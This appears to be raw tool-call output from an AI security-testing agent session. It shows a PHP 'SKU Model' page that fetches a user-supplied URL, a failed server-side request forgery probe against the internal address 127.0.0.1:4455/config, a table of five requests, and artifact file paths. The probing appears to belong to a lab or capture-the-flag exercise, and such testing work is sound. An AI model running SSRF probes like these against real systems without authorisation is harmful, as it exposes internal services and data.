<b>Warning</b>:  file_get_contents(http://skumodel:4455/config): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/config" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.23.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /sku_url.php | 200 | 802 | 53ms | 
2 | /sku_url.php | 200 | 804 | 37ms | 
3 | /sku_url.php | 200 | 698 | 34ms | 
4 | /sku_url.php | 200 | 782 | 42ms | 
5 | /sku_url.php | 200 | 782 | 49ms | 

[info] multi-packet summary: requests=5, sent=5, responses=5, filtered=0, errors=0, status=map[200:5]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/26_do_http_request_ssrf_4455_paths3/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/26_do_http_request_ssrf_4455_paths3/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/26_do_http_request_ssrf_4455_paths3/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/26_do_http_request_ssrf_4455_paths3/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/26_do_http_request_ssrf_4455_paths3/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/26_do_http_request_ssrf_4455_paths3/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/26_do_http_request_ssrf_4455_paths3/manifest.json)
